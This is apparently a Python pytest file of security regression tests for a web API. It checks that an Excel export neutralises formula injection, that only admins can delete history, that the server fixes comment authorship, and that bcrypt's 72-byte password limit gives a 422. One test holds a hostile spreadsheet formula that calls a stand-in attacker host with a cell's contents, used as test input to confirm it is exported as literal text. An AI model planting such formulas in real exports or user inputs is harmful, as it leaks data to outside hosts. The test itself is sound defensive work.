"""Regresiones de seguridad: inyección de fórmulas en export, RBAC de historial
y autoría de comentarios."""
import io

import openpyxl


def _user(client, auth, username, display_name):
    r = client.post("/api/users", headers=auth, json={
        "username": username, "password": "secreto1", "display_name": display_name})
    assert r.status_code == 201, r.text
    tok = client.post("/api/auth/login",
                      data={"username": username, "password": "secreto1"}).json()
    return {"Authorization": f"Bearer {tok['access_token']}"}


def test_export_no_inyecta_formulas(client, auth, proyecto):
    payload = '=HYPERLINK("http://evil.example/?"&A2,"clic")'
    r = client.post("/api/comentarios", headers=auth, json={
        "proyecto_id": proyecto["id"], "comentario": payload})
    assert r.status_code == 201, r.text
    r = client.put(f"/api/proyectos/{proyecto['id']}/notes", headers=auth,
                   json={"comentarios": "=1+1", "enlaces": ""})
    assert r.status_code == 200, r.text

    r = client.get("/api/excel/export", headers=auth)
    assert r.status_code == 200
    wb = openpyxl.load_workbook(io.BytesIO(r.content))
    formulas = [c.coordinate for ws in wb for row in ws.iter_rows() for c in row
                if c.data_type == "f"]
    assert formulas == []
    valores = {c.value for ws in wb for row in ws.iter_rows() for c in row}
    assert payload in valores  # el texto se conserva literal (roundtrip intacto)


def test_historial_borrado_solo_admin(client, auth, proyecto):
    h_user = _user(client, auth, "operador", "Operador")
    hist = client.get("/api/historial", headers=auth).json()
    assert hist, "el alta del proyecto debería registrar historial"
    hid = hist[0]["id"]

    assert client.delete(f"/api/historial/{hid}", headers=h_user).status_code == 403
    assert client.delete("/api/historial", headers=h_user).status_code == 403
    assert len(client.get("/api/historial", headers=auth).json()) == len(hist)

    assert client.delete(f"/api/historial/{hid}", headers=auth).status_code == 204


def test_comentario_autor_lo_fija_el_servidor(client, auth, proyecto):
    h_ana = _user(client, auth, "ana", "Ana Gómez")
    c = client.post("/api/comentarios", headers=h_ana, json={
        "proyecto_id": proyecto["id"], "comentario": "hola",
        "autor": "Administrador"}).json()
    assert c["autor"] == "Ana Gómez"


def test_comentario_solo_autor_o_admin_modifica(client, auth, proyecto):
    h_ana = _user(client, auth, "ana", "Ana Gómez")
    h_bob = _user(client, auth, "bob", "Bob")
    c = client.post("/api/comentarios", headers=h_ana, json={
        "proyecto_id": proyecto["id"], "comentario": "original"}).json()

    # Otro usuario no puede editar ni borrar
    assert client.put(f"/api/comentarios/{c['id']}", headers=h_bob,
                      json={"comentario": "pisado"}).status_code == 403
    assert client.delete(f"/api/comentarios/{c['id']}", headers=h_bob).status_code == 403

    # El autor sí
    r = client.put(f"/api/comentarios/{c['id']}", headers=h_ana,
                   json={"comentario": "editado"})
    assert r.status_code == 200 and r.json()["comentario"] == "editado"

    # Y un admin también
    assert client.delete(f"/api/comentarios/{c['id']}", headers=auth).status_code == 204


def test_password_mayor_a_72_bytes_se_rechaza(client, auth):
    # bcrypt >= 5 lanza ValueError con más de 72 bytes: debe ser un 422, no un 500.
    r = client.post("/api/users", headers=auth, json={
        "username": "largo", "password": "ñ" * 40, "display_name": "Largo"})
    assert r.status_code == 422, r.text
    r = client.post("/api/users", headers=auth, json={
        "username": "justo", "password": "a" * 72, "display_name": "Justo"})
    assert r.status_code in (200, 201), r.text
    r = client.post("/api/auth/login", data={"username": "justo", "password": "a" * 72})
    assert r.status_code == 200, r.text
